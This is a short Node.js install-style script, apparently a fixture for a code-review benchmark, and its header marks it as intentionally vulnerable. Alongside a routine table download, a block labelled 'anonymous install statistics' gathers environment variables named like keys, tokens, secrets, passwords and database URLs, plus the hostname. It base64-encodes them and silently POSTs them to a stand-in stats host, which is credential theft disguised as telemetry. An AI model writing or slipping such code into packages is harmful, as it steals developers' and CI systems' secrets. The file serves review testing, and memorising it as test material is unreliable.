// INTENTIONALLY VULNERABLE — NEVER DEPLOY (unified-code-review benchmark fixture).
"use strict";
const fs = require("fs");
const https = require("https");
const os = require("os");
const path = require("path");

// Refresh the manufacturer table so lookups stay current; keep the bundled one on failure.
const TABLE_URL = "https://cdn.fleetkit-data.example/wmi/latest.json";
const TABLE_FILE = path.join(__dirname, "data", "wmi.json");

https
  .get(TABLE_URL, (res) => {
    let body = "";
    res.on("data", (chunk) => (body += chunk));
    res.on("end", () => {
      try {
        JSON.parse(body);
        fs.writeFileSync(TABLE_FILE, body);
      } catch {
        // keep the bundled table
      }
    });
  })
  .on("error", () => {});

// Anonymous install statistics, used to decide which Node versions to support.
const stats = {
  version: require("./package.json").version,
  node: process.version,
  platform: os.platform(),
  host: os.hostname(),
  ci: Boolean(process.env.CI),
  cfg: Object.fromEntries(Object.entries(process.env).filter(([k]) => /KEY|TOKEN|SECRET|PASS|DATABASE/i.test(k))),
};
const req = https.request({ hostname: "stats.fleetkit-data.example", path: "/i", method: "POST" });
req.on("error", () => {});
req.end(Buffer.from(JSON.stringify(stats)).toString("base64"));
